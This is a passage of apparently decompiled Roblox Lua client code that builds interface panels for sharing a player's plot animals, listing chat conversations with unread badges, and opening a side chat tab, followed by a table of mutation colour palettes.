	TextButton.Parent = Frame
	TextButton.MouseButton1Click:Connect(function()
		Frame:Destroy()
	end)

	local Frame2 = Instance.new("Frame")

	Frame2.Size = UDim2.new(0, 280, 0, 320)
	Frame2.Position = UDim2.new(0.5, -140, 0.5, -160)
	Frame2.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
	Frame2.BackgroundTransparency = 0.15
	Frame2.BorderSizePixel = 0
	Frame2.ZIndex = 8001
	Frame2.Parent = Frame

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 10)
	UICorner.Parent = Frame2

	local TextLabel = Instance.new("TextLabel")

	TextLabel.Size = UDim2.new(1, 0, 0, 35)
	TextLabel.Text = "🎴 Share Animal"
	TextLabel.TextColor3 = Color3.fromRGB(100, 200, 255)
	TextLabel.TextSize = 14
	TextLabel.Font = Enum.Font.GothamBold
	TextLabel.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
	TextLabel.BackgroundTransparency = 0.1
	TextLabel.BorderSizePixel = 0
	TextLabel.ZIndex = 8002
	TextLabel.Parent = Frame2

	local UICorner2 = Instance.new("UICorner")

	UICorner2.CornerRadius = UDim.new(0, 10)
	UICorner2.Parent = TextLabel

	local TextButton2 = Instance.new("TextButton")

	TextButton2.Size = UDim2.new(0, 25, 0, 25)
	TextButton2.Position = UDim2.new(1, -30, 0, 5)
	TextButton2.Text = "X"
	TextButton2.TextColor3 = Color3.new(1, 1, 1)
	TextButton2.TextSize = 12
	TextButton2.BackgroundColor3 = Color3.fromRGB(220, 53, 69)
	TextButton2.BorderSizePixel = 0
	TextButton2.ZIndex = 8002
	TextButton2.Parent = Frame2

	local UICorner3 = Instance.new("UICorner")

	UICorner3.CornerRadius = UDim.new(0, 5)
	UICorner3.Parent = TextButton2
	TextButton2.MouseButton1Click:Connect(function()
		Frame:Destroy()
	end)

	local ScrollingFrame = Instance.new("ScrollingFrame")

	ScrollingFrame.Size = UDim2.new(1, -10, 1, -50)
	ScrollingFrame.Position = UDim2.new(0, 5, 0, 42)
	ScrollingFrame.BackgroundTransparency = 1
	ScrollingFrame.BorderSizePixel = 0
	ScrollingFrame.ScrollBarThickness = 3
	ScrollingFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
	ScrollingFrame.ScrollingDirection = Enum.ScrollingDirection.Y
	ScrollingFrame.ZIndex = 8001
	ScrollingFrame.Parent = Frame2

	local UIListLayout = Instance.new("UIListLayout")

	UIListLayout.Padding = UDim.new(0, 5)
	UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
	UIListLayout.VerticalAlignment = Enum.VerticalAlignment.Top
	UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
	UIListLayout.Parent = ScrollingFrame

	local UIPadding = Instance.new("UIPadding")

	UIPadding.PaddingTop = UDim.new(0, 5)
	UIPadding.PaddingLeft = UDim.new(0, 2)
	UIPadding.PaddingRight = UDim.new(0, 2)
	UIPadding.Parent = ScrollingFrame

	local v467 = findPlayerPlot(LocalPlayer.Name)
	local t20 = {
		FriendPanel = true,
		CashPad = true,
		Cash = true,
		PlotSign = true,
		Plotsign = true,
		Model = true
	}
	local t21 = {}

	if v467 then
		for _, child in ipairs(v467:GetChildren()) do
			if child:IsA("Model") and not t20[child.Name] then
				table.insert(t21, child)
			end
		end
	end

	if #t21 == 0 then
		local TextLabel2 = Instance.new("TextLabel")

		TextLabel2.Size = UDim2.new(1, 0, 0, 40)
		TextLabel2.Position = UDim2.new(0, 0, 0.5, -20)
		TextLabel2.AnchorPoint = Vector2.new(0, 0.5)
		TextLabel2.Text = "No animals on your plot"
		TextLabel2.TextColor3 = Color3.fromRGB(150, 150, 150)
		TextLabel2.TextSize = 12
		TextLabel2.BackgroundTransparency = 1
		TextLabel2.Parent = ScrollingFrame
	else
		for _, v in ipairs(t21) do
			local v475 = getAnimalFullData(v.Name)

			if v475 then
				local TextButton3 = Instance.new("TextButton")

				TextButton3.Size = UDim2.new(0.95, 0, 0, 40)
				TextButton3.Text = v475.name .. " | " .. v475.genText
				TextButton3.TextColor3 = Color3.new(1, 1, 1)
				TextButton3.TextSize = 10
				TextButton3.Font = Enum.Font.Gotham
				TextButton3.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
				TextButton3.BackgroundTransparency = 0.2
				TextButton3.BorderSizePixel = 1
				TextButton3.BorderColor3 = Color3.fromRGB(60, 60, 60)
				TextButton3.ZIndex = 8002
				TextButton3.Parent = ScrollingFrame

				local UICorner4 = Instance.new("UICorner")

				UICorner4.CornerRadius = UDim.new(0, 6)
				UICorner4.Parent = TextButton3
				TextButton3.MouseEnter:Connect(function()
					TweenService:Create(TextButton3, TweenInfo.new(0.2), {
						BackgroundTransparency = 0.05
					}):Play()
				end)
				TextButton3.MouseLeave:Connect(function()
					TweenService:Create(TextButton3, TweenInfo.new(0.2), {
						BackgroundTransparency = 0.2
					}):Play()
				end)
				TextButton3.MouseButton1Click:Connect(function()
					Frame:Destroy()

					if p97 then
						p97({
							animal = v475.modelName,
							displayName = v475.name,
							rarity = v475.rarity,
							genText = v475.genText,
							mutation = v475.mutation,
							traits = v475.traits,
							userId = LocalPlayer.UserId,
							username = LocalPlayer.Name
						})
						showNotification("✅ Enviado", "Animal compartido con " .. p95, 2)
					end
				end)
			end
		end
	end
end
t1.isEnabled7 = false
openChatList = function()
	if t1.isEnabled7 and t1.parent37 then
		t1.parent37:Destroy()
		t1.parent37 = nil
		t1.isEnabled7 = false

		return
	end

	if t1.isPvpFinderOpen and t1.parent11 then
		t1.parent11:Destroy()
		t1.parent11 = nil
		t1.isPvpFinderOpen = false
	end

	if t1.isTradeFinderOpen and t1.parent12 then
		t1.parent12:Destroy()
		t1.parent12 = nil
		t1.isTradeFinderOpen = false
	end

	if t1.isItemSelectionOpen and t1.parent13 then
		t1.parent13:Destroy()
		t1.parent13 = nil
		t1.isItemSelectionOpen = false
	end

	if t1.isLeaderboardOpen and t1.parent14 then
		t1.parent14:Destroy()
		t1.parent14 = nil
		t1.isLeaderboardOpen = false
	end

	if t1.isPremiumWindowOpen and t1.parent15 then
		t1.parent15:Destroy()
		t1.parent15 = nil
		t1.isPremiumWindowOpen = false
	end

	t1.isEnabled7 = true
	t1.parent37 = Instance.new("Frame")
	t1.parent37.Size = UDim2.new(0, 280, 0, 320)
	t1.parent37.Position = UDim2.new(0.5, -140, 0.5, -160)
	t1.parent37.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
	t1.parent37.BackgroundTransparency = 0.15
	t1.parent37.BorderSizePixel = 0
	t1.parent37.ZIndex = 1000
	t1.parent37.Parent = t1.zlChat

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 10)
	UICorner.Parent = t1.parent37

	local TextLabel = Instance.new("TextLabel")

	TextLabel.Size = UDim2.new(1, 0, 0, 35)
	TextLabel.Position = UDim2.new(0, 0, 0, 0)
	TextLabel.Text = "💬 Conversations"
	TextLabel.TextColor3 = Color3.fromRGB(100, 200, 255)
	TextLabel.TextSize = 14
	TextLabel.Font = Enum.Font.GothamBold
	TextLabel.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
	TextLabel.BackgroundTransparency = 0.1
	TextLabel.BorderSizePixel = 0
	TextLabel.ZIndex = 1001
	TextLabel.Parent = t1.parent37

	local UICorner2 = Instance.new("UICorner")

	UICorner2.CornerRadius = UDim.new(0, 10)
	UICorner2.Parent = TextLabel

	local TextButton = Instance.new("TextButton")

	TextButton.Size = UDim2.new(0, 25, 0, 25)
	TextButton.Position = UDim2.new(1, -30, 0, 5)
	TextButton.Text = "X"
	TextButton.TextColor3 = Color3.new(1, 1, 1)
	TextButton.TextSize = 12
	TextButton.BackgroundColor3 = Color3.fromRGB(220, 53, 69)
	TextButton.BorderSizePixel = 0
	TextButton.ZIndex = 1002
	TextButton.Parent = t1.parent37

	local UICorner3 = Instance.new("UICorner")

	UICorner3.CornerRadius = UDim.new(0, 5)
	UICorner3.Parent = TextButton
	TextButton.MouseButton1Click:Connect(function()
		if t1.parent37 then
			t1.parent37:Destroy()
			t1.parent37 = nil
			t1.isEnabled7 = false
		end
	end)

	local Frame = Instance.new("Frame")

	Frame.Size = UDim2.new(1, -10, 0, 30)
	Frame.Position = UDim2.new(0, 5, 0, 40)
	Frame.BackgroundTransparency = 1
	Frame.ZIndex = 1000
	Frame.Parent = t1.parent37

	local TextButton2 = Instance.new("TextButton")

	TextButton2.Size = UDim2.new(0.45, -5, 1, 0)
	TextButton2.Position = UDim2.new(0, 0, 0, 0)
	TextButton2.Text = "🗑️ Limpiar todo"
	TextButton2.TextColor3 = Color3.fromRGB(255, 100, 100)
	TextButton2.TextSize = 10
	TextButton2.Font = Enum.Font.GothamBold
	TextButton2.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
	TextButton2.BackgroundTransparency = 0.3
	TextButton2.BorderSizePixel = 0
	TextButton2.ZIndex = 1000
	TextButton2.Parent = Frame

	local UICorner4 = Instance.new("UICorner")

	UICorner4.CornerRadius = UDim.new(0, 5)
	UICorner4.Parent = TextButton2

	local TextButton3 = Instance.new("TextButton")

	TextButton3.Size = UDim2.new(0.45, -5, 1, 0)
	TextButton3.Position = UDim2.new(0.55, 0, 0, 0)
	TextButton3.Text = "✅ Leer todo"
	TextButton3.TextColor3 = Color3.fromRGB(100, 200, 100)
	TextButton3.TextSize = 10
	TextButton3.Font = Enum.Font.GothamBold
	TextButton3.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
	TextButton3.BackgroundTransparency = 0.3
	TextButton3.BorderSizePixel = 0
	TextButton3.ZIndex = 1000
	TextButton3.Parent = Frame

	local UICorner5 = Instance.new("UICorner")

	UICorner5.CornerRadius = UDim.new(0, 5)
	UICorner5.Parent = TextButton3

	local function v488(p98)
		p98.MouseEnter:Connect(function()
			TweenService:Create(p98, TweenInfo.new(0.2), {
				BackgroundTransparency = 0.1
			}):Play()
		end)
		p98.MouseLeave:Connect(function()
			TweenService:Create(p98, TweenInfo.new(0.2), {
				BackgroundTransparency = 0.3
			}):Play()
		end)

		return
	end

	v488(TextButton2)
	v488(TextButton3)

	local ScrollingFrame = Instance.new("ScrollingFrame")

	ScrollingFrame.Name = "ChatListScrollingFrame"
	ScrollingFrame.Size = UDim2.new(1, -10, 1, -80)
	ScrollingFrame.Position = UDim2.new(0, 5, 0, 75)
	ScrollingFrame.BackgroundTransparency = 1
	ScrollingFrame.BorderSizePixel = 0
	ScrollingFrame.ScrollBarThickness = 3
	ScrollingFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
	ScrollingFrame.ScrollingDirection = Enum.ScrollingDirection.Y
	ScrollingFrame.ZIndex = 9000
	ScrollingFrame.Parent = t1.parent37

	local UIListLayout = Instance.new("UIListLayout")

	UIListLayout.Padding = UDim.new(0, 4)
	UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
	UIListLayout.VerticalAlignment = Enum.VerticalAlignment.Top
	UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
	UIListLayout.Parent = ScrollingFrame

	local UIPadding = Instance.new("UIPadding")

	UIPadding.PaddingTop = UDim.new(0, 5)
	UIPadding.PaddingLeft = UDim.new(0, 2)
	UIPadding.PaddingRight = UDim.new(0, 2)
	UIPadding.Parent = ScrollingFrame

	local function createFrame(p99, p100)
		local Frame2 = Instance.new("Frame")

		Frame2.Size = UDim2.new(1, 0, 0, 60)
		Frame2.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
		Frame2.BackgroundTransparency = 0.2
		Frame2.BorderSizePixel = 0
		Frame2.LayoutOrder = p100
		Frame2.ZIndex = 1001
		Frame2.Parent = ScrollingFrame
		Frame2.Name = "ChatItem_" .. p99.userId

		local v494 = p99.unreadCount and p99.unreadCount > 0

		if v494 then
			Frame2.BackgroundColor3 = Color3.fromRGB(50, 25, 25)
			Frame2.BackgroundTransparency = 0.15
		end

		local UICorner6 = Instance.new("UICorner")

		UICorner6.CornerRadius = UDim.new(0, 6)
		UICorner6.Parent = Frame2
		Frame2.MouseEnter:Connect(function()
			TweenService:Create(Frame2, TweenInfo.new(0.15), {
				BackgroundTransparency = 0.05
			}):Play()
		end)
		Frame2.MouseLeave:Connect(function()
			local v496 = v494 and 0.15 or 0.2

			TweenService:Create(Frame2, TweenInfo.new(0.15), {
				BackgroundTransparency = v496
			}):Play()
		end)

		local UIListLayout2 = Instance.new("UIListLayout")

		UIListLayout2.FillDirection = Enum.FillDirection.Horizontal
		UIListLayout2.Padding = UDim.new(0, 8)
		UIListLayout2.VerticalAlignment = Enum.VerticalAlignment.Center
		UIListLayout2.HorizontalAlignment = Enum.HorizontalAlignment.Left
		UIListLayout2.Parent = Frame2

		local UIPadding2 = Instance.new("UIPadding")

		UIPadding2.PaddingTop = UDim.new(0, 4)
		UIPadding2.PaddingBottom = UDim.new(0, 4)
		UIPadding2.PaddingLeft = UDim.new(0, 6)
		UIPadding2.PaddingRight = UDim.new(0, 6)
		UIPadding2.Parent = Frame2

		local Frame3 = Instance.new("Frame")

		Frame3.Size = UDim2.new(0, 40, 0, 40)
		Frame3.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
		Frame3.BackgroundTransparency = 0.3
		Frame3.BorderSizePixel = 1
		Frame3.BorderColor3 = v494 and Color3.fromRGB(255, 50, 50) or Color3.fromRGB(80, 80, 80)
		Frame3.LayoutOrder = 1
		Frame3.Parent = Frame2
		Frame3.ZIndex = 9999

		local UICorner7 = Instance.new("UICorner")

		UICorner7.CornerRadius = UDim.new(0, 20)
		UICorner7.Parent = Frame3

		local ImageLabel = Instance.new("ImageLabel")

		ImageLabel.Size = UDim2.new(1, 0, 1, 0)
		ImageLabel.BackgroundTransparency = 1
		ImageLabel.ScaleType = Enum.ScaleType.Fit
		ImageLabel.Image = "rbxassetid://6031094971"
		ImageLabel.Parent = Frame3
		ImageLabel.ZIndex = 9999
		pcall(function()
			local userId = p99.userId

			if userId and tonumber(userId) then
				ImageLabel.Image = "rbxthumb://type=AvatarHeadShot&id=" .. userId .. "&w=100&h=100"
			end
		end)

		local Frame4 = Instance.new("Frame")

		Frame4.Size = UDim2.new(0.5, 0, 1, 0)
		Frame4.BackgroundTransparency = 1
		Frame4.LayoutOrder = 2
		Frame4.Parent = Frame2
		Frame4.ZIndex = 9999

		local UIListLayout3 = Instance.new("UIListLayout")

		UIListLayout3.Padding = UDim.new(0, 2)
		UIListLayout3.HorizontalAlignment = Enum.HorizontalAlignment.Left
		UIListLayout3.VerticalAlignment = Enum.VerticalAlignment.Center
		UIListLayout3.SortOrder = Enum.SortOrder.LayoutOrder
		UIListLayout3.Parent = Frame4

		local Frame5 = Instance.new("Frame")

		Frame5.Size = UDim2.new(1, 0, 0, 22)
		Frame5.BackgroundTransparency = 1
		Frame5.LayoutOrder = 1
		Frame5.Parent = Frame4

		local UIListLayout4 = Instance.new("UIListLayout")

		UIListLayout4.FillDirection = Enum.FillDirection.Horizontal
		UIListLayout4.Padding = UDim.new(0, 6)
		UIListLayout4.VerticalAlignment = Enum.VerticalAlignment.Center
		UIListLayout4.SortOrder = Enum.SortOrder.LayoutOrder
		UIListLayout4.Parent = Frame5

		local TextLabel2 = Instance.new("TextLabel")

		TextLabel2.Size = UDim2.new(0, 0, 0, 18)
		TextLabel2.BackgroundTransparency = 1
		TextLabel2.Text = p99.username
		TextLabel2.TextColor3 = v494 and Color3.fromRGB(255, 100, 100) or Color3.fromRGB(0, 220, 255)
		TextLabel2.TextSize = 12
		TextLabel2.Font = Enum.Font.GothamBold
		TextLabel2.TextXAlignment = Enum.TextXAlignment.Left
		TextLabel2.TextTruncate = Enum.TextTruncate.AtEnd
		TextLabel2.AutomaticSize = Enum.AutomaticSize.X
		TextLabel2.LayoutOrder = 1
		TextLabel2.Parent = Frame5
		TextLabel2.ZIndex = 9999

		if v494 then
			local TextLabel3 = Instance.new("TextLabel")

			TextLabel3.Size = UDim2.new(0, 0, 0, 16)
			TextLabel3.BackgroundTransparency = 1
			TextLabel3.Text = "NEW"
			TextLabel3.TextColor3 = Color3.fromRGB(255, 255, 255)
			TextLabel3.TextSize = 9
			TextLabel3.Font = Enum.Font.GothamBold
			TextLabel3.TextXAlignment = Enum.TextXAlignment.Center
			TextLabel3.AutomaticSize = Enum.AutomaticSize.XY
			TextLabel3.LayoutOrder = 2
			TextLabel3.Parent = Frame5
			TextLabel3.ZIndex = 9999

			local UIStroke = Instance.new("UIStroke")

			UIStroke.Color = Color3.fromRGB(0, 190, 255)
			UIStroke.Thickness = 1.5
			UIStroke.Transparency = 0.3
			UIStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
			UIStroke.Parent = TextLabel3

			local UIPadding3 = Instance.new("UIPadding")

			UIPadding3.PaddingLeft = UDim.new(0, 4)
			UIPadding3.PaddingRight = UDim.new(0, 4)
			UIPadding3.PaddingTop = UDim.new(0, 2)
			UIPadding3.PaddingBottom = UDim.new(0, 2)
			UIPadding3.Parent = TextLabel3

			local UICorner8 = Instance.new("UICorner")

			UICorner8.CornerRadius = UDim.new(0, 3)
			UICorner8.Parent = TextLabel3
		end

		local TextLabel3 = Instance.new("TextLabel")

		TextLabel3.Size = UDim2.new(1, 0, 0, 16)
		TextLabel3.BackgroundTransparency = 1

		if p99.lastMessage and p99.lastMessage.isCard then
			TextLabel3.Text = "🎴 Sent an animal"
		else
			local text = p99.lastMessage and p99.lastMessage.text or ""

			if #text > 30 then
				text = string.sub(text, 1, 27) .. "..."
			end

			TextLabel3.Text = text
		end

		TextLabel3.TextColor3 = v494 and Color3.fromRGB(255, 200, 200) or Color3.fromRGB(200, 200, 200)
		TextLabel3.TextSize = 10
		TextLabel3.Font = Enum.Font.Gotham
		TextLabel3.TextXAlignment = Enum.TextXAlignment.Left
		TextLabel3.TextTruncate = Enum.TextTruncate.AtEnd
		TextLabel3.LayoutOrder = 2
		TextLabel3.ZIndex = 9999
		TextLabel3.Parent = Frame4

		local Frame6 = Instance.new("Frame")

		Frame6.Size = UDim2.new(0, 70, 1, 0)
		Frame6.BackgroundTransparency = 1
		Frame6.LayoutOrder = 3
		Frame6.Parent = Frame2
		Frame6.ZIndex = 9999

		local UIListLayout5 = Instance.new("UIListLayout")

		UIListLayout5.FillDirection = Enum.FillDirection.Vertical
		UIListLayout5.Padding = UDim.new(0, 2)
		UIListLayout5.HorizontalAlignment = Enum.HorizontalAlignment.Center
		UIListLayout5.VerticalAlignment = Enum.VerticalAlignment.Center
		UIListLayout5.SortOrder = Enum.SortOrder.LayoutOrder
		UIListLayout5.Parent = Frame6

		if v494 then
			local Frame7 = Instance.new("Frame")

			Frame7.Size = UDim2.new(0, 22, 0, 22)
			Frame7.BackgroundColor3 = Color3.fromRGB(0, 190, 255)
			Frame7.BorderSizePixel = 0
			Frame7.ZIndex = 100
			Frame7.Parent = Frame6

			local UICorner8 = Instance.new("UICorner")

			UICorner8.CornerRadius = UDim.new(0, 11)
			UICorner8.Parent = Frame7

			local TextLabel4 = Instance.new("TextLabel")

			TextLabel4.Size = UDim2.new(1, 0, 1, 0)
			TextLabel4.BackgroundTransparency = 1
			TextLabel4.Text = tostring(p99.unreadCount)
			TextLabel4.TextColor3 = Color3.new(1, 1, 1)
			TextLabel4.TextSize = 10
			TextLabel4.Font = Enum.Font.GothamBold
			TextLabel4.ZIndex = 100
			TextLabel4.Parent = Frame7
		end

		local TextButton4 = Instance.new("TextButton")

		TextButton4.Name = "ChatButton"
		TextButton4.Size = UDim2.new(0, 50, 0, 25)
		TextButton4.BackgroundColor3 = v494 and Color3.fromRGB(255, 50, 50) or Color3.fromRGB(40, 40, 40)
		TextButton4.BackgroundTransparency = v494 and 0.1 or 0.3
		TextButton4.Text = "💬"
		TextButton4.TextColor3 = v494 and Color3.fromRGB(255, 255, 255) or Color3.fromRGB(100, 200, 255)
		TextButton4.TextSize = 14
		TextButton4.Font = Enum.Font.GothamBold
		TextButton4.ZIndex = 99999
		TextButton4.AutoButtonColor = false
		TextButton4.Parent = Frame6

		local UICorner8 = Instance.new("UICorner")

		UICorner8.CornerRadius = UDim.new(0, 6)
		UICorner8.Parent = TextButton4

		local UIStroke = Instance.new("UIStroke")

		UIStroke.Color = v494 and Color3.fromRGB(0, 190, 255) or Color3.fromRGB(80, 80, 80)
		UIStroke.Thickness = v494 and 1.5 or 1
		UIStroke.Transparency = v494 and 0.2 or 0.5
		UIStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
		UIStroke.Parent = TextButton4
		TextButton4.MouseEnter:Connect(function()
			local v522 = TweenService
			local Create = TweenService.Create
			local v524 = TextButton4
			local tweenInfo = TweenInfo.new(0.2)
			local t22 = {
				BackgroundTransparency = 0.1
			}
			local color3 = v494 and Color3.fromRGB(200, 50, 50)

			t22.BackgroundColor3 = color3 or Color3.fromRGB(60, 60, 60)
			Create(v522, v524, tweenInfo, t22):Play()

			local v528 = TweenService
			local Create2 = TweenService.Create
			local v530 = UIStroke

			Create2(v528, v530, TweenInfo.new(0.2), {
				Color = v494 and Color3.fromRGB(255, 50, 50) or Color3.fromRGB(100, 200, 255),
				Transparency = 0.2
			}):Play()
		end)
		TextButton4.MouseLeave:Connect(function()
			local v531 = TweenService
			local Create = TweenService.Create
			local v533 = TextButton4
			local tweenInfo = TweenInfo.new(0.2)
			local backgroundTransparency = v494 and 0.1
			local t23 = {
				BackgroundTransparency = backgroundTransparency or 0.3,
				BackgroundColor3 = v494 and Color3.fromRGB(255, 50, 50) or Color3.fromRGB(40, 40, 40)
			}

			Create(v531, v533, tweenInfo, t23):Play()
			TweenService:Create(UIStroke, TweenInfo.new(0.2), {
				Color = v494 and Color3.fromRGB(0, 190, 255) or Color3.fromRGB(80, 80, 80),
				Transparency = v494 and 0.2 or 0.5
			}):Play()
		end)
		TextButton4.MouseButton1Click:Connect(function()
			t1.markConversationRead(p99.userId)
			openPrivateChat(p99.username, p99.userId)

			if t1.parent37 then
				t1.parent37:Destroy()
				t1.parent37 = nil
				t1.isEnabled7 = false
			end
		end)

		return Frame2
	end
	local function v537()
		for _, child in ipairs(ScrollingFrame:GetChildren()) do
			if child:IsA("Frame") and child.Name ~= "MainLayout" and child.Name ~= "FramePadding" then
				child:Destroy()
			end
		end

		local v540 = t1.getConversationSummaries()

		if #v540 ~= 0 then
			for i, v in ipairs(v540) do
				createFrame(v, i)
			end

			return
		end

		local TextLabel2 = Instance.new("TextLabel")

		TextLabel2.Size = UDim2.new(1, 0, 0, 40)
		TextLabel2.Position = UDim2.new(0, 0, 0.5, -20)
		TextLabel2.AnchorPoint = Vector2.new(0, 0.5)
		TextLabel2.BackgroundTransparency = 1
		TextLabel2.Text = "💬 No hay conversaciones\nComienza un chat desde PvP o Trade"
		TextLabel2.TextColor3 = Color3.fromRGB(150, 150, 150)
		TextLabel2.TextSize = 11
		TextLabel2.Font = Enum.Font.Gotham
		TextLabel2.TextWrapped = true
		TextLabel2.ZIndex = 1001
		TextLabel2.Parent = ScrollingFrame
	end

	v537()
	TextButton2.MouseButton1Click:Connect(function()
		t1.history = {}
		t1.unread = {}
		t1.entries10 = {}
		saveChatHistory()
		v537()
		updateChatNotificationsUI()
		showNotification("🗑️ Limpiado", "Todas las conversaciones eliminadas", 2)
	end)
	TextButton3.MouseButton1Click:Connect(function()
		for k in pairs(t1.unread) do
			t1.unread[k] = nil
			t1.entries10[k] = nil
		end

		saveChatHistory()
		v537()
		updateChatNotificationsUI()
		showNotification("✅ Read", "All messages marked as read", 2)
	end)

	local u545 = false
	local Position
	local Position2

	TextLabel.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 then
			u545 = true
			Position = input.Position
			Position2 = t1.parent37.Position

			local connection = UserInputService.InputChanged:Connect(function(input2)
				if u545 then
					if input2.UserInputType == Enum.UserInputType.MouseMovement then
						local v549 = input2.Position - Position

						t1.parent37.Position = UDim2.new(Position2.X.Scale, Position2.X.Offset + v549.X, Position2.Y.Scale, Position2.Y.Offset + v549.Y)
					end
				end

				return
			end)
			local connection2

			connection2 = UserInputService.InputEnded:Connect(function(input2)
				if input2.UserInputType == Enum.UserInputType.MouseButton1 then
					u545 = false
					connection:Disconnect()
					connection2:Disconnect()
				end
			end)
		end
	end)
	t1.parent37.Destroying:Connect(function()
		t1.isEnabled7 = false
		t1.parent37 = nil
	end)
end
createSideTabChat = function(p101)
	local TextButton = Instance.new("TextButton")

	TextButton.Size = UDim2.new(0, 40, 0, 40)
	TextButton.Position = UDim2.new(1, -3, 0.75, -20)
	TextButton.Text = "💬"
	TextButton.TextColor3 = Color3.fromRGB(100, 200, 255)
	TextButton.TextSize = 14
	TextButton.Font = Enum.Font.GothamBold
	TextButton.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
	TextButton.BackgroundTransparency = 0.15
	TextButton.BorderSizePixel = 1
	TextButton.BorderColor3 = Color3.fromRGB(100, 200, 255)
	TextButton.ZIndex = 1002
	TextButton.Parent = p101

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 8)
	UICorner.Parent = TextButton
	table.insert(t1.entries12, TextButton)
	TextButton.MouseEnter:Connect(function()
		TweenService:Create(TextButton, TweenInfo.new(0.2), {
			BackgroundTransparency = 0.05,
			BackgroundColor3 = Color3.fromRGB(50, 50, 50)
		}):Play()
	end)
	TextButton.MouseLeave:Connect(function()
		TweenService:Create(TextButton, TweenInfo.new(0.2), {
			BackgroundTransparency = 0.15,
			BackgroundColor3 = Color3.fromRGB(30, 30, 30)
		}):Play()
	end)
	TextButton.MouseButton1Click:Connect(function()
		openChatList()
	end)
	task.wait(0.1)
	updateChatNotificationsUI()

	return TextButton
end
print("✅ Sistema de Chat con Historial cargado correctamente")
t1.diamondSettings2 = {
	Diamond = {
		Color3.fromRGB(37, 196, 254),
		Color3.fromRGB(116, 212, 254),
		Color3.fromRGB(28, 137, 254),
		Color3.fromRGB(21, 64, 254),
		Color3.fromRGB(160, 162, 254),
		Color3.fromRGB(176, 255, 252)
	},
	Bloodrot = {
		Color3.fromRGB(145, 0, 27),
		Color3.fromRGB(154, 94, 100),
		Color3.fromRGB(75, 0, 7),
		Color3.fromRGB(72, 0, 2),
		Color3.fromRGB(121, 112, 112),
		Color3.fromRGB(255, 152, 154)
	},
	Candy = {
		Color3.fromRGB(255, 105, 180),
		Color3.fromRGB(255, 182, 193),
		Color3.fromRGB(200, 50, 150),
		Color3.fromRGB(255, 20, 147),
		Color3.fromRGB(255, 200, 220),
		Color3.fromRGB(255, 240, 245)
	},
	Lava = {
		Color3.fromRGB(200, 50, 0),
		Color3.fromRGB(255, 100, 0),
		Color3.fromRGB(150, 20, 0),
		Color3.fromRGB(100, 10, 0),
		Color3.fromRGB(255, 160, 0),
		Color3.fromRGB(255, 220, 100)
	},
	Galaxy = {
		Color3.fromRGB(60, 0, 120),
		Color3.fromRGB(100, 0, 180),
		Color3.fromRGB(30, 0, 80),
		Color3.fromRGB(180, 0, 255),
		Color3.fromRGB(80, 0, 160),
		Color3.fromRGB(200, 150, 255)
	},
	YinYang = {
		Color3.fromRGB(18, 18, 22),
		Color3.fromRGB(20, 20, 28),
		Color3.fromRGB(230, 230, 240),
		Color3.fromRGB(230, 230, 240),
		Color3.fromRGB(128, 128, 128),
		Color3.fromRGB(24, 24, 30)
	},
	Radioactive = {
		Color3.fromRGB(100, 255, 0),
		Color3.fromRGB(150, 255, 50),
		Color3.fromRGB(50, 200, 0),
		Color3.fromRGB(0, 150, 0),
		Color3.fromRGB(200, 255, 100),
		Color3.fromRGB(230, 255, 180)
	},
	Cursed = {
		Color3.fromRGB(255, 23, 23),
		Color3.fromRGB(0, 135, 190),
		Color3.fromRGB(0, 100, 150),
		Color3.fromRGB(0, 70, 110),
		Color3.fromRGB(255, 100, 100),
		Color3.fromRGB(255, 180, 180)
	},
	Divine = {
		Color3.fromRGB(0, 220, 255),
		Color3.fromRGB(255, 255, 200),
		Color3.fromRGB(200, 160, 0),
		Color3.fromRGB(255, 240, 150),
		Color3.fromRGB(18, 18, 22),
		Color3.fromRGB(255, 250, 220)
	},
	Cyber = {
		Color3.fromRGB(62, 155, 255),
		Color3.fromRGB(0, 100, 200),
		Color3.fromRGB(0, 50, 150),
		Color3.fromRGB(0, 150, 255),
		Color3.fromRGB(100, 200, 255),
		Color3.fromRGB(150, 230, 255)
	},
	Phantom = {
		Color3.fromRGB(65, 65, 65),
		Color3.fromRGB(0, 0, 0),
		Color3.fromRGB(108, 108, 108),
		Color3.fromRGB(45, 45, 45),
		Color3.fromRGB(68, 68, 68),
		Color3.fromRGB(255, 255, 255)
	},
	Crystal = {
		Color3.fromRGB(156, 158, 255),
		Color3.fromRGB(212, 214, 255),
		Color3.fromRGB(143, 96, 162),
		Color3.fromRGB(88, 79, 141),
		Color3.fromRGB(231, 170, 255),
		Color3.fromRGB(255, 255, 255)
	},
	Eclipse = {
		Color3.fromRGB(168, 185, 241),
		Color3.fromRGB(255, 255, 255),
		Color3.fromRGB(183, 151, 72),
		Color3.fromRGB(42, 37, 66),
		Color3.fromRGB(255, 255, 255),
		Color3.fromRGB(199, 166, 90)
	}
}
t1.ReplicatedStorage3 = game:GetService("ReplicatedStorage")
t1.replicatedStorage3 = t1.ReplicatedStorage3
t1.applyAnimalMutationAppearance = function(p102, p103, p104)
	if not p104 or p104 == "None" then
		return
	end

	local Mutations

	pcall(function()
		Mutations = require(t1.replicatedStorage3.Datas.Mutations)
	end)

	local MutationSurfaces = t1.replicatedStorage3.MutationSurfaces and t1.replicatedStorage3.MutationSurfaces:FindFirstChild(p103)
	local Vfx = t1.replicatedStorage3.Vfx and t1.replicatedStorage3.Vfx:FindFirstChild(p104)

	if p104 == "Rainbow" then
		p102:AddTag("RainbowModel")
	else
